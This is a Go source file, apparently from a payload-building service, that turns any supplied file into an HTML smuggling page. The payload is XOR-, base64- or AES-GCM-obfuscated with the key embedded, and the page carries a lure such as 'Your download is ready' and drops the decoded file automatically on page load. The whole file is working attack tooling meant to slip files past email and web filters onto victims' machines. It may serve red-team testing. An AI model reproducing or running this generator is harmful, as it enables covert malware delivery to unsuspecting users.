package main

import (
	"bytes"
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"html"

	"github.com/logoscore/logos-golang-factory-core/pkg/factory"
)

func (b *crateBuilder) buildHTMLSmuggle(ctx context.Context, job *factory.Job) (factory.Result, error) {
	req := job.Request
	in, ok := job.Input("payload")
	if !ok {
		return factory.Result{}, factory.Fail("no_inputs", "a payload artifact or file is required")
	}
	stem, err := outputStem(req, ".html")
	if err != nil {
		return factory.Result{}, err
	}

	job.Step(stepFetch.ID, "fetching payload")
	job.Logf("fetching payload %s (%d bytes)", in.Filename, in.Size)
	payload, err := job.ReadInput(ctx, in)
	if err != nil {
		if ctx.Err() != nil {
			return factory.Result{}, ctx.Err()
		}
		job.Logf("failed to read payload: %v", err)
		return factory.Result{}, factory.Fail("input_unreadable", err.Error())
	}

	job.Step(stepPack.ID, "generating HTML smuggling page")
	dlName := sanitizeFilename(stringValue(req.Values, "download_filename"))
	if dlName == "" {
		if err := checkBuildInputRenamed(in); err != nil {
			return factory.Result{}, err
		}
		dlName = sanitizeFilename(in.Filename)
	}
	if dlName == "" {
		dlName = "download.bin"
	}
	dlMime := stringValue(req.Values, "download_media_type")
	if dlMime == "" {
		dlMime = "application/octet-stream"
	}
	obf := stringValue(req.Values, "obfuscation")
	if obf == "" {
		obf = "xor"
	}
	autoDownload := boolValue(req.Values, "auto_download", true)
	title := stringValue(req.Values, "page_title")
	if title == "" {
		title = "Document Download"
	}
	heading := stringValue(req.Values, "heading")
	if heading == "" {
		heading = "Your download is ready"
	}
	message := stringValue(req.Values, "message")
	if message == "" {
		message = "If the download does not start automatically, click the button below."
	}

	htmlBytes, encrypted, err := renderHTMLSmuggle(htmlSmuggleParams{
		Payload:      payload,
		Filename:     dlName,
		MediaType:    dlMime,
		Obfuscation:  obf,
		AutoDownload: autoDownload,
		Title:        title,
		Heading:      heading,
		Message:      message,
	})
	if err != nil {
		return factory.Result{}, err
	}

	outName := stem + ".html"
	job.Step(stepUpload.ID, "uploading "+outName)
	job.Logf("uploading %s: %d bytes (embedded %s, %d bytes, %s)",
		outName, len(htmlBytes), dlName, len(payload), obf)
	if err := job.UploadArtifact(ctx, outName, "text/html; charset=utf-8", bytes.NewReader(htmlBytes)); err != nil {
		job.Logf("upload failed: %v", err)
		return factory.Result{}, err
	}
	job.Logf("uploaded %s", outName)

	var traits []string
	if encrypted {
		traits = append(traits, "encrypted")
	}
	payloadSum := sha256.Sum256(payload)
	return factory.Result{
		Traits: traits,
		Metadata: map[string]any{
			"embedded_filename": dlName,
			"embedded_size":     int64(len(payload)),
			"embedded_sha256":   hex.EncodeToString(payloadSum[:]),
			"obfuscation":       obf,
		},
	}, nil
}

type htmlSmuggleParams struct {
	Payload      []byte
	Filename     string
	MediaType    string
	Obfuscation  string
	AutoDownload bool
	Title        string
	Heading      string
	Message      string
}

func renderHTMLSmuggle(p htmlSmuggleParams) ([]byte, bool, error) {
	var (
		rawEncoded []byte
		keyB64     string
		ivB64      string
		encrypted  bool
		decodeJS   string
	)
	switch p.Obfuscation {
	case "base64":
		rawEncoded = p.Payload
		decodeJS = `async function decodePayload() { return b64ToBytes(DATA); }`
	case "aes-gcm":
		key := make([]byte, 32)
		iv := make([]byte, 12)
		if _, err := rand.Read(key); err != nil {
			return nil, false, err
		}
		if _, err := rand.Read(iv); err != nil {
			return nil, false, err
		}
		block, err := aes.NewCipher(key)
		if err != nil {
			return nil, false, err
		}
		gcm, err := cipher.NewGCM(block)
		if err != nil {
			return nil, false, err
		}
		rawEncoded = gcm.Seal(nil, iv, p.Payload, nil)
		keyB64 = base64.StdEncoding.EncodeToString(key)
		ivB64 = base64.StdEncoding.EncodeToString(iv)
		encrypted = true
		decodeJS = `async function decodePayload() {
  if (!window.crypto || !window.crypto.subtle) {
    throw new Error("Web Crypto (AES-GCM) requires a secure context (HTTPS or localhost).");
  }
  const k = await crypto.subtle.importKey("raw", b64ToBytes(KEY), "AES-GCM", false, ["decrypt"]);
  const plain = await crypto.subtle.decrypt({ name: "AES-GCM", iv: b64ToBytes(IV) }, k, b64ToBytes(DATA));
  return new Uint8Array(plain);
}`
	case "xor":
		key := make([]byte, 16)
		if _, err := rand.Read(key); err != nil {
			return nil, false, err
		}
		xored := make([]byte, len(p.Payload))
		for i, b := range p.Payload {
			xored[i] = b ^ key[i%len(key)]
		}
		rawEncoded = xored
		keyB64 = base64.StdEncoding.EncodeToString(key)
		decodeJS = `async function decodePayload() {
  const raw = b64ToBytes(DATA);
  const k = b64ToBytes(KEY);
  const out = new Uint8Array(raw.length);
  for (let i = 0; i < raw.length; i++) out[i] = raw[i] ^ k[i % k.length];
  return out;
}`
	default:
		return nil, false, factory.Fail("invalid_obfuscation", fmt.Sprintf("unsupported obfuscation mode %q", p.Obfuscation))
	}

	// json.Marshal escapes '<', '>', '&', '\u2028', '\u2029', quotes, and
	// backslashes by default, preventing '</script>' or '<!--' breakout inside
	// an HTML <script> block.
	jsStr := func(s string) string {
		b, _ := json.Marshal(s)
		return string(b)
	}

	var out bytes.Buffer
	out.Grow(base64.StdEncoding.EncodedLen(len(rawEncoded)) + 2048)
	fmt.Fprintf(&out, `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>%s</title>
<style>
  body { font-family: system-ui, -apple-system, sans-serif; background: #f5f7fa; color: #1f2937; display: flex; align-items: center; justify-content: center; min-height: 100vh; margin: 0; }
  .card { background: #fff; border: 1px solid #e5e7eb; border-radius: 12px; padding: 32px; max-width: 460px; width: 90%%; box-shadow: 0 4px 20px rgba(0,0,0,0.06); text-align: center; }
  h1 { font-size: 1.25rem; margin: 0 0 12px; }
  p { color: #4b5563; font-size: 0.95rem; line-height: 1.5; white-space: pre-line; margin: 0 0 24px; }
  button { background: #111827; color: #fff; border: 0; border-radius: 8px; padding: 10px 20px; font-size: 0.95rem; cursor: pointer; }
  button:hover { background: #374151; }
  .file { font-family: ui-monospace, monospace; font-size: 0.85rem; color: #6b7280; margin-top: 12px; }
  .err { color: #b91c1c; font-size: 0.85rem; margin-top: 12px; display: none; }
</style>
</head>
<body>
<div class="card">
  <h1>%s</h1>
  <p>%s</p>
  <button id="dl" type="button">Download %s</button>
  <div class="file">%s</div>
  <div id="err" class="err"></div>
</div>
<script>
const DATA = "`,
		html.EscapeString(p.Title),
		html.EscapeString(p.Heading),
		html.EscapeString(p.Message),
		html.EscapeString(p.Filename),
		html.EscapeString(p.Filename),
	)
	b64Enc := base64.NewEncoder(base64.StdEncoding, &out)
	_, _ = b64Enc.Write(rawEncoded)
	_ = b64Enc.Close()
	out.WriteString("\";\n")
	if keyB64 != "" {
		fmt.Fprintf(&out, "const KEY = %s;\n", jsStr(keyB64))
	}
	if ivB64 != "" {
		fmt.Fprintf(&out, "const IV = %s;\n", jsStr(ivB64))
	}
	fmt.Fprintf(&out, "const FILENAME = %s;\n", jsStr(p.Filename))
	fmt.Fprintf(&out, "const MIME = %s;\n", jsStr(p.MediaType))

	autoBlock := ""
	if p.AutoDownload {
		autoBlock = "window.addEventListener('DOMContentLoaded', () => { triggerDownload(); });"
	}

	fmt.Fprintf(&out, `function b64ToBytes(b64) {
  const bin = atob(b64);
  const out = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
  return out;
}
%s
async function triggerDownload() {
  const errEl = document.getElementById('err');
  if (errEl) { errEl.style.display = 'none'; errEl.textContent = ''; }
  try {
    const bytes = await decodePayload();
    const blob = new Blob([bytes], { type: MIME });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = FILENAME;
    document.body.appendChild(a);
    a.click();
    a.remove();
    setTimeout(() => URL.revokeObjectURL(url), 10000);
  } catch (e) {
    if (errEl) {
      errEl.textContent = e && e.message ? e.message : 'Download failed.';
      errEl.style.display = 'block';
    }
  }
}
document.getElementById('dl').addEventListener('click', () => { triggerDownload(); });
%s
</script>
</body>
</html>
`, decodeJS, autoBlock)

	return out.Bytes(), encrypted, nil
}
